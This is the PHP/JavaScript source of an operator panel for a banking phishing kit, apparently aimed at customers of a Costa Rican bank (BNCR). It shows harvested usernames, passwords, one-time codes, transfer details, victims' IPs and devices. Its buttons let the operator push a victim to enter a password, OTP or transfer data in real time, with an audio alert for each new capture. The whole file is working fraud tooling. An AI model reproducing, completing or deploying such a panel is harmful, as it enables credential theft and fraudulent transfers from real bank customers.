<?php
declare(strict_types=1);
session_start();
if(isset($_GET['salir'])){ session_destroy(); header('Location: guard.php'); exit; }
if(empty($_SESSION['bn_admin'])){ header('Location: guard.php'); exit; }
?>
<!DOCTYPE html>
<html lang="es"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Panel BN</title>
<style>
*{box-sizing:border-box}
body{margin:0;font-family:Arial,sans-serif;background:#0E1420;color:#D7E3F4;font-size:13px}
header{background:#001966;padding:12px 16px;display:flex;align-items:center;gap:12px;flex-wrap:wrap}
header b{font-size:14px}
header .sp{flex:1}
header button,header a{background:#2A6AD7;border:0;color:#fff;padding:8px 12px;border-radius:8px;cursor:pointer;font-size:12px;text-decoration:none}
header a{background:#31405A}
.cnt{background:#2A6AD7;padding:3px 9px;border-radius:20px;font-weight:700}
table{width:100%;border-collapse:collapse}
th{background:#16202F;color:#8FA6C4;font-size:11px;text-transform:uppercase;padding:8px;text-align:left}
td{padding:8px;border-bottom:1px solid #1D2838;vertical-align:top}
tr.r{border-left:4px solid #3A4A63;background:#121A27}
tr.r.pedir_clave{border-left-color:#2A6AD7}
tr.r.pedir_otp{border-left-color:#E08A00}
tr.r.pedir_tx{border-left-color:#8E44AD}
tr.r.tx_datos{border-left-color:#00A3A3}
tr.r.pedir_otp_tx{border-left-color:#D62C2C}
tr.r.finalizar{border-left-color:#1E9E4A}
tr.r.bloqueado{border-left-color:#000;opacity:.55}
.est{font-size:11px;font-weight:700;text-transform:uppercase}
.dato{font-family:Consolas,monospace;font-size:12.5px;word-break:break-all}
.mal{color:#8FA6C4}
.acc button{border:0;border-radius:6px;padding:5px 7px;margin:2px 2px 0 0;font-size:11px;cursor:pointer;background:#22314A;color:#D7E3F4}
.acc button:hover{background:#2F4568}
.acc .cl{background:#1D4ED8}
.acc .ot{background:#B45309}
.acc .tx{background:#6D28D9}
.acc .otx{background:#B91C1C}
.acc .fi{background:#15803D}
.acc .bl{background:#111}
.acc .de{background:#7F1D1D}
.vacio{padding:30px;text-align:center;color:#8FA6C4}
</style></head><body>
<header>
<b>Panel de capturas &middot; BNCR</b>
<span class="cnt" id="total">0</span>
<span class="sp"></span>
<button onclick="cargar()">Recargar</button>
<button onclick="limpiar()">Limpiar todo</button>
<a href="panel.php?salir=1">Salir</a>
</header>
<table>
<thead><tr><th>#</th><th>Estado</th><th>Perfil</th><th>Usuario</th><th>Clave</th><th>OTP</th><th>OTP transferencia</th><th>Transferencia</th><th>IP / Zona</th><th>Equipo</th><th>Hora</th><th>Acciones</th></tr></thead>
<tbody id="cuerpo"><tr><td colspan="12" class="vacio">Cargando...</td></tr></tbody>
</table><script src="js/protege.js"></script>
<script>
var ult = -1;
function esc(v){ return String(v == null ? "" : v).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;"); }
function sonar(){
 try{
  var a = new (window.AudioContext || window.webkitAudioContext)();
  var o = a.createOscillator(); var g = a.createGain();
  o.connect(g); g.connect(a.destination); o.frequency.value = 880; g.gain.value = .08;
  o.start(); setTimeout(function(){ o.stop(); a.close(); }, 180);
 }catch(e){}
}
function accion(acc, id){
 var d = new FormData(); d.append("acc", acc); d.append("id", id);
 fetch("api.php", { method: "POST", body: d }).then(function(){ cargar(); });
}
function limpiar(){
 if(!confirm("\u00BFSeguro que desea borrar todas las capturas?")) return;
 var d = new FormData(); d.append("acc", "limpiar");
 fetch("api.php", { method: "POST", body: d }).then(function(){ ult = -1; cargar(); });
}
function cargar(){
 fetch("api.php?acc=lista").then(function(r){ return r.json(); }).then(function(j){
  if(!j.ok){ document.getElementById("cuerpo").innerHTML = '<tr><td colspan="12" class="vacio">Sesi\u00F3n vencida. <a href="guard.php">Entrar</a></td></tr>'; return; }
  document.getElementById("total").innerHTML = j.total;
  if(ult >= 0 && j.total > ult) sonar();
  ult = j.total;
  if(!j.filas.length){ document.getElementById("cuerpo").innerHTML = '<tr><td colspan="12" class="vacio">Sin llegadas todav\u00EDa.</td></tr>'; return; }
  var h = [];
  j.filas.forEach(function(f){
   var tx = f.banco ? ('<div class="dato">' + esc(f.banco) + '</div><div class="dato">' + esc(f.cuenta) + '</div><div class="dato">' + esc(f.tipo_id) + ' ' + esc(f.identificacion) + '</div><div class="dato">' + esc(f.nombre) + '</div><div class="dato">\u20A1 ' + esc(f.monto) + ' &middot; ' + esc(f.concepto) + '</div>') : '<span class="mal">sin datos</span>';
   h.push('<tr class="r ' + esc(f.estado) + '">' +
    '<td>' + f.id + '</td>' +
    '<td><span class="est">' + esc(f.estado) + '</span></td>' +
    '<td>' + esc(f.perfil) + '</td>' +
    '<td class="dato">' + esc(f.usuario) + '</td>' +
    '<td class="dato">' + esc(f.clave) + '</td>' +
    '<td class="dato">' + esc(f.otp) + '</td>' +
    '<td class="dato">' + esc(f.otp_tx) + '</td>' +
    '<td>' + tx + '</td>' +
    '<td class="dato">' + esc(f.ip) + '<br>' + esc(f.zona) + '</td>' +
    '<td class="mal" style="max-width:190px">' + esc((f.ua || "").slice(0, 70)) + '</td>' +
    '<td class="mal">' + esc((f.creado || "").replace("T", " ").slice(0, 19)) + '</td>' +
    '<td class="acc">' +
     '<button class="cl" onclick="accion(\'pedir_clave\',' + f.id + ')">Clave</button>' +
     '<button class="ot" onclick="accion(\'pedir_otp\',' + f.id + ')">OTP</button>' +
     '<button class="tx" onclick="accion(\'pedir_tx\',' + f.id + ')">Transferir</button>' +
     '<button class="otx" onclick="accion(\'pedir_otp_tx\',' + f.id + ')">OTP tx</button>' +
     '<button class="fi" onclick="accion(\'finalizar\',' + f.id + ')">Finalizar</button>' +
     '<button class="bl" onclick="accion(' + (f.bloqueado == 1 ? "'desbloquear'" : "'bloquear'") + ',' + f.id + ')">' + (f.bloqueado == 1 ? "Desbloquear" : "Bloquear") + '</button>' +
     '<button class="de" onclick="accion(\'eliminar\',' + f.id + ')">Borrar</button>' +
    '</td></tr>');
  });
  document.getElementById("cuerpo").innerHTML = h.join("");
 });
}
cargar();
setInterval(cargar, 4000);
</script>
</body></html>